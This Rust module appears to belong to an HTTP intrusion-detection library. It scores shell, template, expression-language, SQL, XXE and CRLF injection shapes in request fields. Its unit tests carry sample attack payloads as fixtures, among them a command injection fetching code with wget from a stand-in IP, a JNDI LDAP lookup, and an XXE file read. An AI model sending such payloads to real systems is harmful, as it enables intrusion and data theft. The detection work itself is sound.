//! Shell and template metacharacter structure, expression-language and other injection
//! shapes, matched on each field's most decoded view.

use std::collections::BTreeSet;

use crate::descriptor::{CompiledMarkers, InjectionFamily};
use crate::features::{Collector, FeatureKind, FeatureResult, Prepared, Role};
use crate::span::Evidence;

/// Matches kept per pattern and field.
const MAX_MATCHES: usize = 2;
/// Strength added per additional distinct family (layered injection).
const FAMILY_BONUS: f64 = 0.1;

/// Runs the injection extractor.
pub fn extract(p: &Prepared<'_>, m: &CompiledMarkers) -> Option<FeatureResult> {
    let mut c = Collector::new(FeatureKind::Injection, m.limits().max_evidence);
    let mut families: BTreeSet<InjectionFamily> = BTreeSet::new();
    let mut best = 0.0f64;
    for f in &p.fields {
        let last = f.last();
        if last.is_empty() {
            continue;
        }
        let body_like = matches!(
            f.role,
            Role::Body | Role::BodyParam | Role::BodyKey | Role::Raw
        );
        for pat in &m.injection {
            // A line break followed by a header is only an injection outside bodies.
            if pat.family == InjectionFamily::Crlf && body_like {
                continue;
            }
            for mt in pat.regex.find_iter(&last.bytes).take(MAX_MATCHES) {
                if mt.start() == mt.end() {
                    continue;
                }
                families.insert(pat.family);
                best = best.max(pat.strength);
                c.label(pat.label.clone());
                let span = last.raw_span(mt.start(), mt.end(), f.layers.field_end);
                c.evidence(Evidence::new(
                    p.raw,
                    span,
                    f.field.clone(),
                    pat.label.clone(),
                ));
            }
        }
    }
    if families.is_empty() {
        return None;
    }
    let extra = families.len().saturating_sub(1) as f64;
    c.raise(best + FAMILY_BONUS * extra);
    c.finish()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::descriptor::MarkerDescriptor;
    use crate::features::prepare;
    use crate::http::{HttpLimits, parse_http};

    fn run(req: &[u8]) -> Option<FeatureResult> {
        let m = MarkerDescriptor::starter().unwrap().compile().unwrap();
        let v = parse_http(req, &HttpLimits::default());
        let p = prepare(req, Some(&v), "http", &m);
        extract(&p, &m)
    }

    fn labels(req: &[u8]) -> Vec<String> {
        run(req).map(|r| r.labels).unwrap_or_default()
    }

    #[test]
    fn shell_shapes() {
        let l = labels(b"GET /cgi?host=x%3Bwget%20http%3A%2F%2F203.0.113.9%2Fa HTTP/1.1\r\n\r\n");
        assert!(l.iter().any(|x| x.contains("shell separator")), "{l:?}");
        let l = labels(b"GET /cgi?host=x$(id) HTTP/1.1\r\n\r\n");
        assert!(l.iter().any(|x| x.contains("substitution")), "{l:?}");
        let l = labels(b"GET /cgi?host=a${IFS}b HTTP/1.1\r\n\r\n");
        assert!(l.iter().any(|x| x.contains("IFS")), "{l:?}");
    }

    #[test]
    fn template_and_expression_shapes() {
        let l = labels(b"GET /p?name={{7*7}} HTTP/1.1\r\n\r\n");
        assert!(l.iter().any(|x| x.contains("template expression")), "{l:?}");
        let req = b"GET / HTTP/1.1\r\nX-Api: ${jndi:ldap://203.0.113.9/x}\r\n\r\n";
        let r = run(req).unwrap();
        assert!(
            r.labels.iter().any(|x| x.contains("naming-service")),
            "{r:?}"
        );
        assert!(r.value >= 0.9);
        assert!(r.evidence.iter().all(|e| e.span.within(req.len())));
        let l = labels(b"GET /p?x=%25%7B%28%23a%3D1%29%7D HTTP/1.1\r\n\r\n");
        assert!(l.iter().any(|x| x.contains("object-graph")), "{l:?}");
    }

    #[test]
    fn sql_xxe_crlf() {
        let l = labels(b"GET /p?id=1'%20or%20'a'='a HTTP/1.1\r\n\r\n");
        assert!(l.iter().any(|x| x.contains("tautology")), "{l:?}");
        let req = b"POST /x HTTP/1.1\r\nContent-Type: application/xml\r\n\r\n<!DOCTYPE r [<!ENTITY e SYSTEM \"file:///x\">]><r>&e;</r>";
        let l = labels(req);
        assert!(l.iter().any(|x| x.contains("external XML entity")), "{l:?}");
        let l = labels(b"GET /p?next=%0d%0aSet-Cookie:%20a=b HTTP/1.1\r\n\r\n");
        assert!(l.iter().any(|x| x.contains("CRLF")), "{l:?}");
    }

    #[test]
    fn negatives() {
        for req in [
            &b"GET /search?q=cat+food&page=2 HTTP/1.1\r\nCookie: a=1; id=2; sh=3\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64)\r\n\r\n"[..],
            b"POST /api HTTP/1.1\r\nContent-Type: application/json\r\n\r\n{\"color\":\"#fff\",\"title\":\"a & b\"}",
            b"GET /a.css HTTP/1.1\r\nAccept: text/css,*/*;q=0.1\r\n\r\n",
        ] {
            assert!(run(req).is_none(), "{:?}", run(req));
        }
    }

    #[test]
    fn multiple_families_raise_value() {
        let one = run(b"GET /p?a=${jndi:x} HTTP/1.1\r\n\r\n").unwrap().value;
        let two = run(b"GET /p?a=${jndi:x}&b=x;id HTTP/1.1\r\n\r\n")
            .unwrap()
            .value;
        assert!(two > one);
    }
}
